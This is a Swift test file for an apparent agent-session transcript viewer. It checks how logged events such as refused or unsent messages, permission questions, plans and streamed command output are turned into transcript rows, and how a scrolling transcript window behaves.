        for size in [1, 262_144] { #expect(try row([file(Self.hashes[0], "build.log", .integer(Int64(size)))]).pictures?.first?.file?.size == size) }
    }

    /// The words of a person are no photo, whatever is in them. That is written down, because a copy of an older app has the photos so.
    @Test func whoeverWritesSuchAnAddressSendsNoPhoto() throws {
        let address = "monad-attachment:\(Self.hashes[0])"
        for text in [address, "\(address)\nLook"] {
            let row = try row([words(text)])
            #expect(row.content == .prompt(text: text, id: "p") && row.pictures == [] && row.prompt == NewPrompt(id: "p", text: text))
        }
        for text in ["Look\n\(address)", "\(address) Look"] { #expect(try row([words(text)]).pictures == nil) }
    }

    // MARK: A message that went back

    private func refusal(_ id: String, _ refused: String = "model") -> TranscriptRow.Content {
        .refused(OptionRefused(refused: .init(rawValue: refused), promptId: id, waits: .choice, message: "Cannot set this"))
    }

    /// The agent never got it, and once it goes out the log has it a second time.
    @Test func aRefusedMessageIsMarked() {
        let rows = build([asks(1, "go", id: "p"), refuses(2, "p"), chooses(3, "sonnet"), asks(4, "go", id: "p"), says(5, "ok")])
        #expect(rows.map(\.wentBack) == [true, nil, nil, nil, nil])
        #expect(rows[0].content == .prompt(text: "go", id: "p"))
        #expect(rows[0].isPrompt && rows[0].lastSeq == 2)
        #expect(rows[1].content == refusal("p"))
        #expect(rows[3].content == .prompt(text: "go", id: "p"))
    }

    @Test func eachRefusalIsAboutTheNewestOne() {
        let rows = build([asks(1, "go", id: "p"), refuses(2, "p"), asks(3, "go", id: "p"), refuses(4, "p", "effort"), asks(5, "go", id: "p")])
        #expect(rows.map(\.wentBack) == [true, nil, true, nil, nil])
        #expect(rows.map(\.lastSeq) == [2, 2, 4, 4, 5])
        #expect(rows[3].content == refusal("p", "effort"))
    }

    /// The turn that ended with it is over: a message of another turn is none of its business.
    @Test func aRefusalMarksOnlyItsMessage() {
        let rows = build([asks(1, "one", id: "a"), says(2, "ok"), LogEvent(seq: 3, kind: .turnEnded), asks(4, "two", id: "b"), refuses(5, "b"), refuses(6, "gone")])
        #expect(rows.map(\.wentBack) == [nil, nil, true, nil, nil])
    }

    /// A later monadd can let something else be chosen.
    @Test func whatWasRefusedCanBeAWordOfLater() {
        let rows = build([asks(1, "go", id: "p"), refuses(2, "p", "speed")])
        #expect(rows[0].wentBack == true)
        #expect(rows[1].content == refusal("p", "speed"))
    }

    /// Nobody can say which message that was, so it is an error like the others.
    @Test func withoutAMessageItIsAFailure() {
        let rows = build([asks(1, "go", id: "p"), refuses(2, nil)])
        #expect(rows.map(\.wentBack) == [nil, nil])
        #expect(rows[1].content == .failure(message: "Cannot set this"))
    }

    /// Whatever ended its turn, the agent never had it. One that was typed at the computer has no id.
    @Test(arguments: [true, false], ["p", nil]) func aMessageThatWasNeverSentIsMarked(isCancelled: Bool, id: String?) {
        let rows = build([asks(1, "one", id: "a"), says(2, "ok"), asks(3, "go", id: id), keepsBack(4, 3, isCancelled: isCancelled), asks(5, "go", id: id), says(6, "ok")])
        #expect(rows.map(\.wentBack) == [nil, nil, true, nil, nil, nil])
        #expect(rows[2].lastSeq == 4)
        #expect(rows[3].content == (isCancelled ? .stopped(reason: "cancelled") : .failure(message: "monad stopped")))
    }

    /// Its row says it for as long as nothing newer is said, and the queue is asked where it does not.
    @Test func theRowSaysWhatBecomesOfIt() {
        func becomes(_ end: LogEvent) -> [LogEvent.Becomes?] { build([asks(1, "go", id: "p"), end]).map(\.becomes) }
        #expect(becomes(keepsBack(2, 1, becomes: "waits")) == [.waits, .waits] && becomes(keepsBack(2, 1, becomes: "goes_on")) == [.goesOn, .goesOn])
        #expect(becomes(keepsBack(2, 1, becomes: "dropped")) == [.dropped, .dropped] && becomes(keepsBack(2, 1, isCancelled: true)) == [.dropped, .dropped])
        #expect(becomes(keepsBack(2, 1)) == [nil, nil] && becomes(refuses(2, "p")) == [nil, nil])
        var refused = refuses(2, "p")
        refused.payload = .object((refused.payload.object ?? [:]).merging(["notSent": 1, "becomes": "dropped"]) { $1 })
        #expect(becomes(refused) == [.dropped, .dropped])
    }

    /// The computer says of a message that waits which one it is, and no turn ended with it.
    @Test func theRowKeepsWhichMessageWaits() {
        let held = LogEvent(seq: 2, kind: .error, payload: ["message": "A message waits.", "heldFor": "asking", "promptId": "p"])
        let rows = build([asks(1, "go", id: "p"), held, LogEvent(seq: 3, kind: .error, payload: ["message": "x", "promptId": "p"])])
        #expect(rows.map(\.held?.promptId) == [nil, "p", nil] && rows[1].held?.heldFor == .asking)
        #expect(rows[1].content == .failure(message: "A message waits.") && rows.allSatisfy { $0.wentBack == nil })
    }

    /// What only tells of something ends no turn: a command goes on, and so does a question. What failed can be the end of it, as before.
    @Test func whatOnlyTellsOfSomethingEndsNothing() {
        func rows(_ more: [String: JSONValue]) -> [TranscriptRow] {
            let tells = LogEvent(seq: 4, kind: .error, payload: .object(["message": "It still runs."].merging(more) { $1 }))
            return build([asks(1, "go"), calls(2, "a", ["title": "sleep 60", "status": "in_progress"]), question(3, "b", "rm x"), tells])
        }
        let told = rows(["notice": true])
        #expect(told.map(\.isNotice) == [nil, nil, nil, true] && told[3].content == .failure(message: "It still runs."))
        #expect(told[1].call?.status == .inProgress && told[2].call?.isAsking == true)
        // Nothing else says so, and a computer from before the field cannot.
        for more in [[:], ["notice": false], ["notice": 1], ["notice": "true"]] as [[String: JSONValue]] {
            let failed = rows(more)
            #expect(failed.allSatisfy { $0.isNotice == nil } && failed[1].call?.status == ToolCall.stopped && failed[2].call?.isAsking == false)
        }
    }

    /// The number is that of a message, or it says nothing here.
    @Test func onlyAMessageIsMarkedAsNotSent() {
        let rows = build([asks(1, "go", id: "p"), says(2, "ok"), keepsBack(3, 2), keepsBack(4, 99)])
        #expect(rows.map(\.wentBack) == [nil, nil, nil, nil])
    }

    /// The copy on the phone is not made anew for this version.
    @Test func rowsOfAnEarlierVersionAreRead() throws {
        let kept = """
            [{"position":1,"lastSeq":1,"ts":"t","content":{"prompt":{"text":"go","id":"p"}}},
             {"position":2,"lastSeq":2,"ts":"t","content":{"failure":{"message":"Cannot set this"}}},
             {"position":3,"lastSeq":3,"ts":"t","content":{"other":{"kind":"options_changed"}}}]
            """
        let rows = try JSONDecoder().decode([TranscriptRow].self, from: Data(kept.utf8))
        #expect(rows.map(\.content) == [.prompt(text: "go", id: "p"), .failure(message: "Cannot set this"), .other(kind: "options_changed")])
        #expect(rows.map(\.wentBack) == [nil, nil, nil])
        let now = build([asks(1, "go", id: "p"), refuses(2, "p"), chooses(3, "sonnet", "low"), LogEvent(seq: 4, kind: .error, payload: ["message": "x", "notice": true])])
        #expect(try JSONDecoder().decode([TranscriptRow].self, from: JSONEncoder().encode(now)) == now)
    }

    @Test func aPlanIsOneRowPerTurn() {
        let plan = { (seq: Int64, status: String) in
            update(seq, ["sessionUpdate": "plan", "entries": [["content": "look", "status": .string(status)]]])
        }
        let rows = build([asks(1, "a"), plan(2, "pending"), says(3, "x"), plan(4, "completed"), asks(5, "b"), plan(6, "pending")])
        let plans: [PlanEntry.Status] = rows.compactMap { if case .plan(let entries) = $0.content { entries[0].status } else { nil } }
        #expect(plans == [.completed, .pending])
    }

    @Test func longOutputKeepsItsBeginningAndItsEnd() {
        let long = "START" + String(repeating: "x", count: 100_000) + "END"
        let rows = build([calls(1, "t", ["content": [["type": "content", "content": ["type": "text", "text": .string(long)]]]])])
        guard case .tool(let call)? = rows.first?.content, let output = call.output else { Issue.record("\(rows.count)"); return }
        #expect(output.hasPrefix("START") && output.hasSuffix("END") && output.count < 47_000)
        #expect(call.isCut)
    }

    // MARK: What a command prints

    private static let note = "\n[The rest comes when the command has ended.]"

    /// The computer writes its note after so many characters, and then nothing more until the end. The command did not print it.
    @Test func piecesGoBehindEachOther() throws {
        func state(_ log: [LogEvent]) throws -> ToolCall { try #require(build(log).first { $0.key == "t" }?.call) }
        var log = [asks(1, "go"), calls(2, "t", ["kind": "execute", "status": "in_progress"]), prints(3, "t", "one\ntw"), says(4, "It runs."), prints(5, "t", "o\n"), prints(6, "t", "three\n")]
        let running = try state(log)
        #expect((running.output, running.isPieces, running.restIsLater, running.isOver) == ("one\ntwo\nthree\n", true, nil, false))
        for event in [prints(7, "t", Self.note, isNote: true), LogEvent(seq: 8, kind: .turnEnded)] {
            log.append(event)
            let call = try state(log)
            #expect((call.output, call.isPieces, call.restIsLater) == ("one\ntwo\nthree\n", true, true), "\(event.seq)")
        }
        let whole = try state(log + [ends(9, "t", "zero\none\ntwo\nthree\nfour\n")])
        #expect((whole.output, whole.isPieces, whole.restIsLater) == ("zero\none\ntwo\nthree\nfour\n", nil, nil))
    }

    /// Codex can answer while its command still runs.
    @Test func theEndCanComeAfterTheTurn() throws {
        var log = [asks(1, "go"), calls(2, "t", ["status": "in_progress"]), prints(3, "t", "1\n"), LogEvent(seq: 4, kind: .turnEnded), prints(5, "t", "2\n")]
        #expect(build(log).map(\.position) == [1, 2] && build(log)[1].call?.output == "1\n2\n")
        log += [ends(6, "t", "0\n1\n2\n")]
        #expect(build(log).map(\.position) == [1, 2])
        let call = try #require(build(log)[1].call)
        #expect((call.output, call.isPieces, call.status) == ("0\n1\n2\n", nil, .completed))
    }

    @Test func anEndWithoutTextLeavesThePieces() throws {
        let call = try #require(build([calls(1, "t"), prints(2, "t", "1\n"), ends(3, "t")]).first?.call)
        #expect((call.output, call.isPieces, call.status) == ("1\n", true, .completed))
    }

    /// The most that monadd sends: 15,000 characters before the pieces, as many in them and as many at the end, and two sentences between them.
    @Test func theEndIsNotCutASecondTime() throws {
        let text = ["a", "b", "c"].map { String(repeating: $0, count: 15_000) }.joined(separator: "\n[More than 1018570 characters are left out here]\n")
        let call = try #require(build([calls(1, "t"), ends(2, "t", text)]).first?.call)
        #expect(call.output == text && !call.isCut)
    }

    /// Why somebody is asked is on the card. Under the step it would stay for good.
    @Test func whatAQuestionSaysIsNoPurpose() throws {
        let why = "With a yes it may also run outside its sandbox."
        let question = LogEvent(
            seq: 3, kind: .permissionRequested,
            payload: [
                "toolCall": ["toolCallId": "t", "rawInput": ["command": "ls", "description": .string(why)], "content": [["type": "content", "content": ["type": "text", "text": .string(why)]]]],
                "options": [["optionId": "y", "kind": "allow_once"]],
            ])
        let call = try #require(build([asks(1, "go"), calls(2, "t"), question])[1].call)
        #expect((call.command, call.purpose, call.output, call.isAsking) == ("ls", nil, nil, true))
        #expect(try build(recorded("claude-shell")).compactMap { $0.call?.purpose } == ["Create shell-probe.txt and confirm it exists", "Create shell-probe.txt in the current directory"])
    }

    @Test func aLongReplyInManyPiecesIsFast() {
        var builder = TranscriptBuilder()
        builder.apply(asks(1, "go"))
        let started = ThreadTime.now
        for seq in 2...60_000 { builder.apply(says(Int64(seq), "word ")) }
        #expect(builder.takeChanges().count == 2)
        #expect(ThreadTime.now - started < .seconds(10))
    }
}

struct Unexpected: Error { init(_: some Any) {} }

@Suite struct TranscriptWindowTests {
    private func rows(_ range: ClosedRange<Int64>) -> [TranscriptRow] {
        range.map { TranscriptRow(position: $0, lastSeq: $0, ts: "", content: .stopped(reason: "\($0)")) }
    }

    @Test func followsTheEndAndLetsGoOfTheBeginning() {
        var window = TranscriptWindow(newest: rows(1...5), limit: 6)
        window.update(rows(5...9))
        #expect(window.rows.map(\.position) == [4, 5, 6, 7, 8, 9])
        #expect(window.isAtEnd)
    }

    @Test func goingBackLetsGoOfTheEndAndComesBackToIt() {
        var window = TranscriptWindow(newest: rows(10...15), limit: 6)
        window.extend(withOlder: rows(6...9))
        #expect(window.rows.map(\.position) == Array(6...11))
        #expect(!window.isAtEnd)
        // What is new is not in it, and what changed in it is.
        var changed = rows(8...8)
        changed[0].lastSeq = 99
        window.update(changed + rows(16...17))
        #expect(window.rows.map(\.position) == Array(6...11))
        #expect(window.rows[2].lastSeq == 99)
        window.extend(withNewer: rows(12...17), reachesEnd: true)
        #expect(window.rows.map(\.position) == Array(12...17))
        #expect(window.isAtEnd)
    }

    @Test func rowsThatOverlapAreThereOnce() {
        var window = TranscriptWindow(newest: rows(5...8), limit: 100)
        window.extend(withOlder: rows(1...6))
        window.extend(withNewer: rows(7...10), reachesEnd: true)
        window.update(rows(3...4) + rows(10...11))
        #expect(window.rows.map(\.position) == Array(1...11))
    }
}
